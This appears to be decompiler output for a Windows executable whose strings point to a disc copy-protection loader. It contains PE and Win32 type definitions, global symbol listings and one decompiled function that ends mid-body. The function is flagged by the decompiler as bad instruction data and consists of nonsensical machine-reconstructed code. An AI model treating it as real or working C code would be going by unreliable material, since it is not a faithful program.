typedef unsigned char   undefined;

typedef unsigned char    bool;
typedef unsigned char    byte;
typedef unsigned int    dword;
typedef unsigned long long    GUID;
typedef pointer32 ImageBaseOffset32;

typedef unsigned char    uchar;
typedef unsigned int    uint;
typedef unsigned long    ulong;
typedef unsigned long long    ulonglong;
typedef unsigned char    undefined1;
typedef unsigned short    undefined2;
typedef unsigned int    undefined4;
typedef unsigned long long    undefined6;
typedef unsigned long long    undefined8;
typedef unsigned short    ushort;
typedef unsigned short    wchar16;
typedef short    wchar_t;
typedef unsigned short    word;
typedef struct CLIENT_ID CLIENT_ID, *PCLIENT_ID;

struct CLIENT_ID {
    void *UniqueProcess;
    void *UniqueThread;
};

typedef union IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryUnion IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryUnion, *PIMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryUnion;

typedef struct IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryStruct IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryStruct, *PIMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryStruct;

struct IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryStruct {
    dword OffsetToDirectory:31;
    dword DataIsDirectory:1;
};

union IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryUnion {
    dword OffsetToData;
    struct IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryStruct IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryStruct;
};

typedef struct _cpinfo _cpinfo, *P_cpinfo;

typedef uint UINT;

typedef uchar BYTE;

struct _cpinfo {
    UINT MaxCharSize;
    BYTE DefaultChar[2];
    BYTE LeadByte[12];
};

typedef struct _cpinfo *LPCPINFO;

typedef ulong DWORD;

typedef DWORD LCTYPE;

typedef struct _STARTUPINFOA _STARTUPINFOA, *P_STARTUPINFOA;

typedef char CHAR;

typedef CHAR *LPSTR;

typedef ushort WORD;

typedef BYTE *LPBYTE;

typedef void *HANDLE;

struct _STARTUPINFOA {
    DWORD cb;
    LPSTR lpReserved;
    LPSTR lpDesktop;
    LPSTR lpTitle;
    DWORD dwX;
    DWORD dwY;
    DWORD dwXSize;
    DWORD dwYSize;
    DWORD dwXCountChars;
    DWORD dwYCountChars;
    DWORD dwFillAttribute;
    DWORD dwFlags;
    WORD wShowWindow;
    WORD cbReserved2;
    LPBYTE lpReserved2;
    HANDLE hStdInput;
    HANDLE hStdOutput;
    HANDLE hStdError;
};

typedef struct _SECURITY_ATTRIBUTES _SECURITY_ATTRIBUTES, *P_SECURITY_ATTRIBUTES;

typedef void *LPVOID;

typedef int BOOL;

struct _SECURITY_ATTRIBUTES {
    DWORD nLength;
    LPVOID lpSecurityDescriptor;
    BOOL bInheritHandle;
};

typedef struct _WIN32_FIND_DATAA _WIN32_FIND_DATAA, *P_WIN32_FIND_DATAA;

typedef struct _WIN32_FIND_DATAA *LPWIN32_FIND_DATAA;

typedef struct _FILETIME _FILETIME, *P_FILETIME;

typedef struct _FILETIME FILETIME;

struct _FILETIME {
    DWORD dwLowDateTime;
    DWORD dwHighDateTime;
};

struct _WIN32_FIND_DATAA {
    DWORD dwFileAttributes;
    FILETIME ftCreationTime;
    FILETIME ftLastAccessTime;
    FILETIME ftLastWriteTime;
    DWORD nFileSizeHigh;
    DWORD nFileSizeLow;
    DWORD dwReserved0;
    DWORD dwReserved1;
    CHAR cFileName[260];
    CHAR cAlternateFileName[14];
};

typedef struct _STARTUPINFOA *LPSTARTUPINFOA;

typedef struct _TIME_ZONE_INFORMATION _TIME_ZONE_INFORMATION, *P_TIME_ZONE_INFORMATION;

typedef long LONG;

typedef wchar_t WCHAR;

typedef struct _SYSTEMTIME _SYSTEMTIME, *P_SYSTEMTIME;

typedef struct _SYSTEMTIME SYSTEMTIME;

struct _SYSTEMTIME {
    WORD wYear;
    WORD wMonth;
    WORD wDayOfWeek;
    WORD wDay;
    WORD wHour;
    WORD wMinute;
    WORD wSecond;
    WORD wMilliseconds;
};

struct _TIME_ZONE_INFORMATION {
    LONG Bias;
    WCHAR StandardName[32];
    SYSTEMTIME StandardDate;
    LONG StandardBias;
    WCHAR DaylightName[32];
    SYSTEMTIME DaylightDate;
    LONG DaylightBias;
};

typedef struct _OVERLAPPED _OVERLAPPED, *P_OVERLAPPED;

typedef ulong ULONG_PTR;

typedef union _union_518 _union_518, *P_union_518;

typedef struct _struct_519 _struct_519, *P_struct_519;

typedef void *PVOID;

struct _struct_519 {
    DWORD Offset;
    DWORD OffsetHigh;
};

union _union_518 {
    struct _struct_519 s;
    PVOID Pointer;
};

struct _OVERLAPPED {
    ULONG_PTR Internal;
    ULONG_PTR InternalHigh;
    union _union_518 u;
    HANDLE hEvent;
};

typedef struct _TIME_ZONE_INFORMATION *LPTIME_ZONE_INFORMATION;

typedef struct _RTL_CRITICAL_SECTION _RTL_CRITICAL_SECTION, *P_RTL_CRITICAL_SECTION;

typedef struct _RTL_CRITICAL_SECTION *PRTL_CRITICAL_SECTION;

typedef PRTL_CRITICAL_SECTION LPCRITICAL_SECTION;

typedef struct _RTL_CRITICAL_SECTION_DEBUG _RTL_CRITICAL_SECTION_DEBUG, *P_RTL_CRITICAL_SECTION_DEBUG;

typedef struct _RTL_CRITICAL_SECTION_DEBUG *PRTL_CRITICAL_SECTION_DEBUG;

typedef struct _LIST_ENTRY _LIST_ENTRY, *P_LIST_ENTRY;

typedef struct _LIST_ENTRY LIST_ENTRY;

struct _RTL_CRITICAL_SECTION {
    PRTL_CRITICAL_SECTION_DEBUG DebugInfo;
    LONG LockCount;
    LONG RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    ULONG_PTR SpinCount;
};

struct _LIST_ENTRY {
    struct _LIST_ENTRY *Flink;
    struct _LIST_ENTRY *Blink;
};

struct _RTL_CRITICAL_SECTION_DEBUG {
    WORD Type;
    WORD CreatorBackTraceIndex;
    struct _RTL_CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    DWORD EntryCount;
    DWORD ContentionCount;
    DWORD Flags;
    WORD CreatorBackTraceIndexHigh;
    WORD SpareWORD;
};

typedef struct _OVERLAPPED *LPOVERLAPPED;

typedef struct _CONTEXT _CONTEXT, *P_CONTEXT;

typedef struct _CONTEXT CONTEXT;

typedef CONTEXT *PCONTEXT;

typedef PCONTEXT LPCONTEXT;

typedef struct _FLOATING_SAVE_AREA _FLOATING_SAVE_AREA, *P_FLOATING_SAVE_AREA;

typedef struct _FLOATING_SAVE_AREA FLOATING_SAVE_AREA;

struct _FLOATING_SAVE_AREA {
    DWORD ControlWord;
    DWORD StatusWord;
    DWORD TagWord;
    DWORD ErrorOffset;
    DWORD ErrorSelector;
    DWORD DataOffset;
    DWORD DataSelector;
    BYTE RegisterArea[80];
    DWORD Cr0NpxState;
};

struct _CONTEXT {
    DWORD ContextFlags;
    DWORD Dr0;
    DWORD Dr1;
    DWORD Dr2;
    DWORD Dr3;
    DWORD Dr6;
    DWORD Dr7;
    FLOATING_SAVE_AREA FloatSave;
    DWORD SegGs;
    DWORD SegFs;
    DWORD SegEs;
    DWORD SegDs;
    DWORD Edi;
    DWORD Esi;
    DWORD Ebx;
    DWORD Edx;
    DWORD Ecx;
    DWORD Eax;
    DWORD Ebp;
    DWORD Eip;
    DWORD SegCs;
    DWORD EFlags;
    DWORD Esp;
    DWORD SegSs;
    BYTE ExtendedRegisters[512];
};

typedef struct _SYSTEMTIME *LPSYSTEMTIME;

typedef struct _SECURITY_ATTRIBUTES *LPSECURITY_ATTRIBUTES;

typedef struct _EXCEPTION_RECORD _EXCEPTION_RECORD, *P_EXCEPTION_RECORD;

typedef struct _EXCEPTION_RECORD EXCEPTION_RECORD;

typedef EXCEPTION_RECORD *PEXCEPTION_RECORD;

struct _EXCEPTION_RECORD {
    DWORD ExceptionCode;
    DWORD ExceptionFlags;
    struct _EXCEPTION_RECORD *ExceptionRecord;
    PVOID ExceptionAddress;
    DWORD NumberParameters;
    ULONG_PTR ExceptionInformation[15];
};

typedef CHAR *LPCSTR;

typedef LONG *PLONG;

typedef CHAR *LPCH;

typedef struct _OSVERSIONINFOA _OSVERSIONINFOA, *P_OSVERSIONINFOA;

struct _OSVERSIONINFOA {
    DWORD dwOSVersionInfoSize;
    DWORD dwMajorVersion;
    DWORD dwMinorVersion;
    DWORD dwBuildNumber;
    DWORD dwPlatformId;
    CHAR szCSDVersion[128];
};

typedef struct _OSVERSIONINFOA *LPOSVERSIONINFOA;

typedef WCHAR *LPWSTR;

typedef WCHAR *PCNZWCH;

typedef WCHAR *LPWCH;

typedef DWORD ACCESS_MASK;

typedef WCHAR *LPCWSTR;

typedef DWORD LCID;

typedef CHAR *PCNZCH;

typedef struct IMAGE_DOS_HEADER IMAGE_DOS_HEADER, *PIMAGE_DOS_HEADER;

struct IMAGE_DOS_HEADER {
    char e_magic[2]; // Magic number
    word e_cblp; // Bytes of last page
    word e_cp; // Pages in file
    word e_crlc; // Relocations
    word e_cparhdr; // Size of header in paragraphs
    word e_minalloc; // Minimum extra paragraphs needed
    word e_maxalloc; // Maximum extra paragraphs needed
    word e_ss; // Initial (relative) SS value
    word e_sp; // Initial SP value
    word e_csum; // Checksum
    word e_ip; // Initial IP value
    word e_cs; // Initial (relative) CS value
    word e_lfarlc; // File address of relocation table
    word e_ovno; // Overlay number
    word e_res[4][4]; // Reserved words
    word e_oemid; // OEM identifier (for e_oeminfo)
    word e_oeminfo; // OEM information; e_oemid specific
    word e_res2[10][10]; // Reserved words
    dword e_lfanew; // File address of new exe header
    byte e_program[64]; // Actual DOS program
};

typedef struct tm tm, *Ptm;

struct tm {
    int tm_sec;
    int tm_min;
    int tm_hour;
    int tm_mday;
    int tm_mon;
    int tm_year;
    int tm_wday;
    int tm_yday;
    int tm_isdst;
};

typedef ULONG_PTR SIZE_T;

typedef struct _EXCEPTION_POINTERS _EXCEPTION_POINTERS, *P_EXCEPTION_POINTERS;

struct _EXCEPTION_POINTERS {
    PEXCEPTION_RECORD ExceptionRecord;
    PCONTEXT ContextRecord;
};

typedef struct _FILETIME *LPFILETIME;

typedef int (*FARPROC)(void);

typedef struct HKEY__ HKEY__, *PHKEY__;

struct HKEY__ {
    int unused;
};

typedef DWORD *LPDWORD;

typedef struct HKEY__ *HKEY;

typedef HKEY *PHKEY;

typedef WORD *LPWORD;

typedef int INT;

typedef struct HINSTANCE__ HINSTANCE__, *PHINSTANCE__;

struct HINSTANCE__ {
    int unused;
};

typedef BOOL *LPBOOL;

typedef uint *PUINT;

typedef void *LPCVOID;

typedef struct _FILETIME *PFILETIME;

typedef struct HINSTANCE__ *HINSTANCE;

typedef struct HWND__ HWND__, *PHWND__;

typedef struct HWND__ *HWND;

struct HWND__ {
    int unused;
};

typedef HINSTANCE HMODULE;

typedef struct IMAGE_OPTIONAL_HEADER32 IMAGE_OPTIONAL_HEADER32, *PIMAGE_OPTIONAL_HEADER32;

typedef struct IMAGE_DATA_DIRECTORY IMAGE_DATA_DIRECTORY, *PIMAGE_DATA_DIRECTORY;

struct IMAGE_DATA_DIRECTORY {
    ImageBaseOffset32 VirtualAddress;
    dword Size;
};

struct IMAGE_OPTIONAL_HEADER32 {
    word Magic;
    byte MajorLinkerVersion;
    byte MinorLinkerVersion;
    dword SizeOfCode;
    dword SizeOfInitializedData;
    dword SizeOfUninitializedData;
    ImageBaseOffset32 AddressOfEntryPoint;
    ImageBaseOffset32 BaseOfCode;
    ImageBaseOffset32 BaseOfData;
    pointer32 ImageBase;
    dword SectionAlignment;
    dword FileAlignment;
    word MajorOperatingSystemVersion;
    word MinorOperatingSystemVersion;
    word MajorImageVersion;
    word MinorImageVersion;
    word MajorSubsystemVersion;
    word MinorSubsystemVersion;
    dword Win32VersionValue;
    dword SizeOfImage;
    dword SizeOfHeaders;
    dword CheckSum;
    word Subsystem;
    word DllCharacteristics;
    dword SizeOfStackReserve;
    dword SizeOfStackCommit;
    dword SizeOfHeapReserve;
    dword SizeOfHeapCommit;
    dword LoaderFlags;
    dword NumberOfRvaAndSizes;
    struct IMAGE_DATA_DIRECTORY DataDirectory[16];
};

typedef struct IMAGE_RESOURCE_DIRECTORY_ENTRY_NameStruct IMAGE_RESOURCE_DIRECTORY_ENTRY_NameStruct, *PIMAGE_RESOURCE_DIRECTORY_ENTRY_NameStruct;

struct IMAGE_RESOURCE_DIRECTORY_ENTRY_NameStruct {
    dword NameOffset:31;
    dword NameIsString:1;
};

typedef struct IMAGE_FILE_HEADER IMAGE_FILE_HEADER, *PIMAGE_FILE_HEADER;

struct IMAGE_FILE_HEADER {
    word Machine; // 332
    word NumberOfSections;
    dword TimeDateStamp;
    dword PointerToSymbolTable;
    dword NumberOfSymbols;
    word SizeOfOptionalHeader;
    word Characteristics;
};

typedef struct IMAGE_NT_HEADERS32 IMAGE_NT_HEADERS32, *PIMAGE_NT_HEADERS32;

struct IMAGE_NT_HEADERS32 {
    char Signature[4];
    struct IMAGE_FILE_HEADER FileHeader;
    struct IMAGE_OPTIONAL_HEADER32 OptionalHeader;
};

typedef struct IMAGE_RESOURCE_DIRECTORY_ENTRY IMAGE_RESOURCE_DIRECTORY_ENTRY, *PIMAGE_RESOURCE_DIRECTORY_ENTRY;

typedef union IMAGE_RESOURCE_DIRECTORY_ENTRY_NameUnion IMAGE_RESOURCE_DIRECTORY_ENTRY_NameUnion, *PIMAGE_RESOURCE_DIRECTORY_ENTRY_NameUnion;

union IMAGE_RESOURCE_DIRECTORY_ENTRY_NameUnion {
    struct IMAGE_RESOURCE_DIRECTORY_ENTRY_NameStruct IMAGE_RESOURCE_DIRECTORY_ENTRY_NameStruct;
    dword Name;
    word Id;
};

struct IMAGE_RESOURCE_DIRECTORY_ENTRY {
    union IMAGE_RESOURCE_DIRECTORY_ENTRY_NameUnion NameUnion;
    union IMAGE_RESOURCE_DIRECTORY_ENTRY_DirectoryUnion DirectoryUnion;
};

typedef struct IMAGE_RESOURCE_DIR_STRING_U_18 IMAGE_RESOURCE_DIR_STRING_U_18, *PIMAGE_RESOURCE_DIR_STRING_U_18;

struct IMAGE_RESOURCE_DIR_STRING_U_18 {
    word Length;
    wchar16 NameString[9];
};

typedef struct IMAGE_SECTION_HEADER IMAGE_SECTION_HEADER, *PIMAGE_SECTION_HEADER;

typedef union Misc Misc, *PMisc;

typedef enum SectionFlags {
    IMAGE_SCN_TYPE_NO_PAD=8,
    IMAGE_SCN_RESERVED_0001=16,
    IMAGE_SCN_CNT_CODE=32,
    IMAGE_SCN_CNT_INITIALIZED_DATA=64,
    IMAGE_SCN_CNT_UNINITIALIZED_DATA=128,
    IMAGE_SCN_LNK_OTHER=256,
    IMAGE_SCN_LNK_INFO=512,
    IMAGE_SCN_RESERVED_0040=1024,
    IMAGE_SCN_LNK_REMOVE=2048,
    IMAGE_SCN_LNK_COMDAT=4096,
    IMAGE_SCN_GPREL=32768,
    IMAGE_SCN_MEM_16BIT=131072,
    IMAGE_SCN_MEM_PURGEABLE=131072,
    IMAGE_SCN_MEM_LOCKED=262144,
    IMAGE_SCN_MEM_PRELOAD=524288,
    IMAGE_SCN_ALIGN_1BYTES=1048576,
    IMAGE_SCN_ALIGN_2BYTES=2097152,
    IMAGE_SCN_ALIGN_4BYTES=3145728,
    IMAGE_SCN_ALIGN_8BYTES=4194304,
    IMAGE_SCN_ALIGN_16BYTES=5242880,
    IMAGE_SCN_ALIGN_32BYTES=6291456,
    IMAGE_SCN_ALIGN_64BYTES=7340032,
    IMAGE_SCN_ALIGN_128BYTES=8388608,
    IMAGE_SCN_ALIGN_256BYTES=9437184,
    IMAGE_SCN_ALIGN_512BYTES=10485760,
    IMAGE_SCN_ALIGN_1024BYTES=11534336,
    IMAGE_SCN_ALIGN_2048BYTES=12582912,
    IMAGE_SCN_ALIGN_4096BYTES=13631488,
    IMAGE_SCN_ALIGN_8192BYTES=14680064,
    IMAGE_SCN_LNK_NRELOC_OVFL=16777216,
    IMAGE_SCN_MEM_DISCARDABLE=33554432,
    IMAGE_SCN_MEM_NOT_CACHED=67108864,
    IMAGE_SCN_MEM_NOT_PAGED=134217728,
    IMAGE_SCN_MEM_SHARED=268435456,
    IMAGE_SCN_MEM_EXECUTE=536870912,
    IMAGE_SCN_MEM_READ=1073741824,
    IMAGE_SCN_MEM_WRITE=2147483648
} SectionFlags;

union Misc {
    dword PhysicalAddress;
    dword VirtualSize;
};

struct IMAGE_SECTION_HEADER {
    char Name[8];
    union Misc Misc;
    ImageBaseOffset32 VirtualAddress;
    dword SizeOfRawData;
    dword PointerToRawData;
    dword PointerToRelocations;
    dword PointerToLinenumbers;
    word NumberOfRelocations;
    word NumberOfLinenumbers;
    enum SectionFlags Characteristics;
};

typedef struct IMAGE_RESOURCE_DATA_ENTRY IMAGE_RESOURCE_DATA_ENTRY, *PIMAGE_RESOURCE_DATA_ENTRY;

struct IMAGE_RESOURCE_DATA_ENTRY {
    dword OffsetToData;
    dword Size;
    dword CodePage;
    dword Reserved;
};

typedef struct IMAGE_RESOURCE_DIRECTORY IMAGE_RESOURCE_DIRECTORY, *PIMAGE_RESOURCE_DIRECTORY;

struct IMAGE_RESOURCE_DIRECTORY {
    dword Characteristics;
    dword TimeDateStamp;
    word MajorVersion;
    word MinorVersion;
    word NumberOfNamedEntries;
    word NumberOfIdEntries;
};

typedef LONG LSTATUS;

typedef ACCESS_MASK REGSAM;

typedef char *va_list;

typedef uint size_t;



undefined1 DAT_9d2e8b33;
undefined DAT_40213348;
char DAT_d287f533;
undefined6 UNK_16c00e38;
undefined4 UNK_30bc2333;
undefined DAT_c10df6e5;
int UNK_ffffffba;
undefined s_atad_motsuc_00428174;
undefined *DAT_0042d3dc;
undefined DAT_90870972;
undefined DAT_004282d4;
undefined DAT_0042cf40;
undefined DAT_0042cf48;
HANDLE DAT_0042cb28;
HANDLE DAT_0042cb2c;
undefined DAT_004282d8;
undefined DAT_004282e8;
undefined DAT_004282f8;
string s_C-DILLA_0042856c;
string s_.txt2_0042866c;
undefined DAT_00428674;
string s_INTERACTIVE_0042867c;
undefined DAT_0042dda0;
undefined4 DAT_0042cfb0;
undefined2 DAT_00428a80;
string s_Windows_NT_no_admite_este_produc_00428aa8;
int DAT_0042cfb0;
char *DAT_0042cfb4;
undefined1 DAT_00429314;
LPCSTR lpName_00429318;
LPCSTR DAT_0042cfb4;
undefined4 DAT_0042dc00;
uint DAT_0042dc00;
undefined4 DAT_0042dc04;
undefined DAT_00428110;
short DAT_0042d3c0;
undefined2 DAT_0042d000;
undefined2 DAT_0042d3c0;
undefined4 DAT_00429448;
uint DAT_00429448;
undefined *DAT_0042d3cc;
int DAT_00429448;
undefined *DAT_0042d3c4;
undefined *DAT_0042d3c8;
short DAT_0042d3d0;
ushort DAT_0042d3d0;
FARPROC DAT_0042d3cc;
FARPROC DAT_0042d3c8;
FARPROC DAT_0042d3c4;
undefined DAT_00429450;
undefined DAT_00429460;
undefined DAT_00429478;
undefined DAT_00429490;
char *DAT_0042cf38;
undefined1 UNK_01728b00;
uint DAT_0042cf38;
byte UNK_00000000;
string s_Secdrv_00429674;
string s_\\.\%s_0042967c;
LPVOID DAT_0042d5f8;
undefined4 *DAT_0042d5f8;
undefined DAT_7ffe0000;
int DAT_0042d5f8;
HANDLE DAT_0042fe8c;
int DAT_0042d6fc;
uint DAT_0042b9bc;
int DAT_0042989c;
undefined *PTR_DAT_00429690;
WORD DAT_0042d622;
WORD DAT_0042d620;
WORD DAT_0042d61e;
WORD DAT_0042d61a;
WORD DAT_0042d618;
int DAT_0042d610;
undefined DAT_0042d61c;
undefined DAT_0042d624;
WORD UNK_0042d626;
undefined1 DAT_0042d628;
int DAT_0042bf10;
int DAT_0042bf14;
int DAT_0042bf18;
undefined4 DAT_0042d828;
uint DAT_0042ee60;
undefined4 DAT_0042ed60;
int DAT_0042da48;
undefined4 DAT_0042d644;
undefined *DAT_0042fe9c;
undefined DAT_00428000;
undefined DAT_00428004;
undefined DAT_00428008;
undefined DAT_00428014;
int DAT_0042d684;
undefined DAT_0042d680;
undefined1 DAT_0042d67c;
undefined4 *DAT_0042fe98;
int DAT_0042fe94;
undefined DAT_00428018;
undefined DAT_00428020;
undefined DAT_00428024;
undefined DAT_00428028;
undefined DAT_0042d654;
undefined DAT_0042d650;
undefined DAT_0042d64c;
void *ExceptionList;
undefined DAT_0042d648;
byte *DAT_0042fe90;
LPSTR DAT_0042d688;
undefined LAB_004118a0;
undefined DAT_004261d0;
int DAT_0042d690;
undefined *PTR___exit_004298b0;
int DAT_0042d718;
int DAT_0042fe84;
LONG *lpAddend_0042fe88;
LCID DAT_0042d718;
undefined LAB_004117c8;
undefined4 DAT_004298c8;
undefined4 DAT_004298c4;
int DAT_004298cc;
undefined *PTR_DAT_0042991c;
undefined *PTR_DAT_0042990c;
undefined *PTR_DAT_004298fc;
undefined *PTR_DAT_004298dc;
undefined DAT_004298d8;
int DAT_004299a8;
pointer PTR_LOOP_00429998;
undefined *PTR_LOOP_0042999c;
undefined *PTR_LOOP_0042b9b8;
undefined4 DAT_004299a8;
int DAT_0042d6f8;
undefined *DAT_0042d700;
undefined DAT_0042bcb0;
undefined DAT_0042bcd0;
undefined DAT_0042c0c8;
undefined *PTR_DAT_0042b9c4;
undefined *PTR_DAT_0042b9c0;
undefined *PTR_FUN_0042c208;
undefined *PTR_FUN_0042c214;
undefined *PTR_FUN_0042c20c;
undefined DAT_004261c0;
undefined DAT_004261e0;
PCNZWCH lpSrcStr_00426298;
int DAT_0042d730;
PCNZCH lpSrcStr_00426294;
UINT DAT_0042d728;
undefined4 DAT_0042bb28;
pointer PTR_DAT_0042bc90;
undefined DAT_0042c9d4;
DWORD DAT_0042bfa8;
undefined DAT_0042c0f0;
int DAT_0042d7f0;
undefined4 DAT_0042d738;
undefined4 DAT_0042bfc0;
undefined4 DAT_0042bfb0;
int DAT_0042d794;
short DAT_0042d786;
short DAT_0042d7da;
int DAT_0042d7e8;
undefined *PTR_DAT_0042bfa0;
undefined *PTR_DAT_0042bfa4;
byte *DAT_0042d7ec;
undefined DAT_004262e0;
undefined DAT_0042d744;
undefined DAT_0042d798;
LPTIME_ZONE_INFORMATION lpTimeZoneInformation_0042d740;
uint DAT_0042bfb0;
uint DAT_0042bfc0;
int DAT_0042d738;
short DAT_0042d7d8;
uint DAT_0042d7e4;
uint DAT_0042d7e0;
uint DAT_0042d7dc;
ushort DAT_0042d7da;
short DAT_0042d784;
uint DAT_0042d790;
uint DAT_0042d78c;
uint DAT_0042d788;
ushort DAT_0042d786;
int DAT_0042bfb4;
int DAT_0042bfc4;
int DAT_0042bfb8;
int DAT_0042bfc8;
undefined DAT_0042c99c;
undefined DAT_0042c9a0;
undefined4 DAT_0042c9d8;
undefined DAT_0042d7f8;
int DAT_0042fe80;
int DAT_0042ee68;
int DAT_0042d81c;
LCID DAT_0042d820;
UINT DAT_0042da30;
undefined4 DAT_0042da34;
undefined DAT_0042ee64;
undefined DAT_0042da38;
undefined DAT_0042da3c;
undefined DAT_0042da40;
int DAT_0042da44;
undefined1 DAT_0042bfd0;
undefined4 DAT_0042bfd8;
uint DAT_0042da44;
int DAT_0042d728;
undefined4 DAT_0042da30;
LCID DAT_0042da34;
undefined1 DAT_0042d930;
int DAT_0042da30;
int DAT_0042ee60;
int DAT_004298b4;
UINT DAT_0042ee60;
undefined4 DAT_0042ed64;
undefined DAT_0042969a;
char *DAT_0042d688;
int *DAT_0042d664;
LPSTR *DAT_0042fe90;
undefined DAT_0042d674;
undefined DAT_0042d65c;
undefined DAT_0042d658;
LPSTR lpFilename_0042da50;
int DAT_0042db58;
undefined *DAT_0042db5c;
int DAT_0042ed60;
undefined4 DAT_0042c178;
pointer PTR_FUN_0042c208;
int DAT_0042d734;
ushort DAT_0042db9e;
ushort DAT_0042dba0;
ushort DAT_0042db94;
undefined DAT_0042dbe8;
int DAT_0042d66c;
FARPROC DAT_0042dbcc;
FARPROC DAT_0042dbd0;
FARPROC DAT_0042dbd4;
undefined1 DAT_0042dbe0;
int *DAT_0042d66c;
int DAT_0042dbec;
int DAT_0042dbf0;
int DAT_0042dbf8;
int *DAT_0042d668;
undefined4 *DAT_0042d66c;
undefined DAT_00428180;
undefined DAT_004281b8;
undefined DAT_004281a8;
undefined DAT_0042943c;
FARPROC DAT_0042d3d4;
FARPROC DAT_0042d3d8;
FARPROC DAT_0042d3dc;
FARPROC DAT_0042d3e0;
FARPROC DAT_0042d3e4;
FARPROC DAT_0042d3e8;
FARPROC DAT_0042d3ec;
FARPROC DAT_0042d3f0;
FARPROC DAT_0042d3f4;
undefined DAT_004294a0;
undefined DAT_004294b0;
undefined DAT_004294c8;
undefined DAT_004294e0;
undefined DAT_004294f0;
undefined DAT_00429500;
undefined DAT_00429510;
undefined DAT_00429520;
undefined DAT_00429530;
undefined DAT_00429540;
FARPROC DAT_0042d3fc;
FARPROC DAT_0042d3f8;
undefined DAT_00429558;
undefined DAT_00429568;
undefined DAT_00429580;
uint DAT_0042d4d8;
string s_.text_004295b8;
undefined4 DAT_0042d4d8;
undefined DAT_0042d4c8;
FARPROC DAT_0042d4dc;
FARPROC DAT_0042d4e0;
string s_drvmgt.dll_0042962c;
string s_Setup_00429638;
string s_Remove_00429640;
undefined DAT_004295e0;
undefined DAT_004295f0;
undefined DAT_00429610;
undefined DAT_00429620;
undefined DAT_00429648;
undefined DAT_00429658;
HMODULE DAT_0042d5e8;
void *ProcessEnvironmentBlock;
int DAT_0042d5ec;
undefined DAT_0042d4ec;
undefined DAT_0042d568;
undefined DAT_0042d4e8;
undefined DAT_0042d4f0;
int DAT_0042d5f0;
undefined4 DAT_0042d5f0;
undefined4 DAT_0042d5f4;
int DAT_0042d5f4;
undefined DAT_00429600;
CLIENT_ID ClientId;

// WARNING: Control flow encountered bad instruction data
// WARNING: Instruction at (ram,0x00404045) overlaps instruction at (ram,0x00404044)
// 
// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void __fastcall
FUN_00404090(undefined2 *param_1,undefined4 *param_2,undefined1 *param_3,uint param_4,
            undefined4 param_5,uint *param_6,undefined4 *param_7,undefined4 param_8,uint param_9)

{
  uint *puVar1;
  undefined4 uVar2;
  code *pcVar3;
  byte bVar4;
  ushort uVar5;
  uint uVar6;
  uint uVar7;
  uint in_EAX;
  undefined2 *extraout_ECX;
  uint *unaff_EBX;
  uint unaff_EBP;
  undefined1 *puVar9;
  undefined1 *unaff_ESI;
  undefined4 *unaff_EDI;
  undefined1 *puVar10;
  undefined2 in_ES;
  byte bVar11;
  undefined1 in_CF;
  byte in_AF;
  undefined1 in_ZF;
  char in_SF;
  char in_OF;
  unkbyte10 in_ST4;
  undefined8 uVar12;
  int unaff_retaddr;
  int iVar8;
  
  do {
    if (((bool)in_CF || (bool)in_ZF) || (!(bool)in_OF)) {
code_r0x004040d6:
      LOCK();
      *(uint **)(param_1 + 0x13a155e7) = unaff_EBX;
      UNLOCK();
code_r0x004040e2:
                    // WARNING: Could not recover jumptable at 0x004040e5. Too many branches
                    // WARNING: Treating indirect jump as call
      (*(code *)*param_2)();
      return;
    }
    if ((bool)in_ZF || in_OF != in_SF) {
      uVar2 = in((short)param_2);
      *unaff_EDI = uVar2;
      pcVar3 = (code *)swi(3);
      (*pcVar3)();
      return;
    }
    DAT_9d2e8b33 = (undefined1)in_EAX;
    while ((bool)in_ZF || in_OF != in_SF) {
      if (!(bool)in_CF && !(bool)in_ZF) {
        pcVar3 = (code *)swi(3);
        (*pcVar3)();
        return;
      }
      uVar2 = in((short)param_2);
      *unaff_EDI = uVar2;
      DAT_d287f533 = (char)(in_EAX - *unaff_EBX) - in_CF;
      uVar6 = in(0x54);
      bVar11 = 0x7264975e < uVar6 ||
               CARRY4(uVar6 + 0x8d9b68a1,
                      (uint)(in_EAX < *unaff_EBX || in_EAX - *unaff_EBX < (uint)(byte)in_CF));
      pcVar3 = (code *)swi(0x49);
      uVar12 = (*pcVar3)();
      param_2 = (undefined4 *)((int)((ulonglong)uVar12 >> 0x20) + 1);
      bVar4 = (byte)uVar12 + 0x5c;
      uVar6 = CONCAT31((int3)((ulonglong)uVar12 >> 8),
                       ((bVar4 - bVar11) - (char)((ulonglong)uVar12 >> 8)) -
                       ((byte)uVar12 < 0xa4 || bVar4 < bVar11));
      uVar7 = uVar6 + 0x35608485;
      if (uVar7 != 0) {
        if ((POPCOUNT(uVar7 & 0xff) & 1U) == 0) {
          return;
        }
        bVar4 = *(byte *)((int)unaff_EBX + (uVar7 & 0xff));
        in_AF = 9 < (bVar4 & 0xf) | in_AF;
        uVar6 = CONCAT31((int3)(uVar7 >> 8),bVar4 + in_AF * -6) & 0xffffff0f;
        puVar10 = (undefined1 *)(unaff_retaddr + 1U & (uint)extraout_ECX);
        uVar5 = CONCAT11(0x3b,(char)uVar6);
        iVar8 = CONCAT22((short)(uVar6 >> 0x10),uVar5);
        unaff_EDI = (undefined4 *)(puVar10 + 1);
        puVar9 = unaff_ESI + 1;
        *puVar10 = *unaff_ESI;
        if ((POPCOUNT((uint)puVar10 & 0xff) & 1U) == 0) {
          in_EAX = iVar8 + 0x229bdd31;
          in_ES = (undefined2)((uint6)uRam16c00e38 >> 0x20);
          param_1 = extraout_ECX;
          goto code_r0x00404081;
        }
        uRam30bc2333 = CONCAT31((int3)((uint)iVar8 >> 8),
                                *(undefined1 *)((int)unaff_EBX + (uVar5 & 0xff)));
        param_1 = (undefined2 *)
                  CONCAT31((int3)((uint)extraout_ECX >> 8),(char)extraout_ECX - unaff_ESI[0x3f]);
        goto code_r0x004040d6;
      }
      in_EAX = (uint)(byte)((uVar6 < 0xca9f7b7b) + 0x8a);
      unaff_EDI = (undefined4 *)(unaff_retaddr + 1);
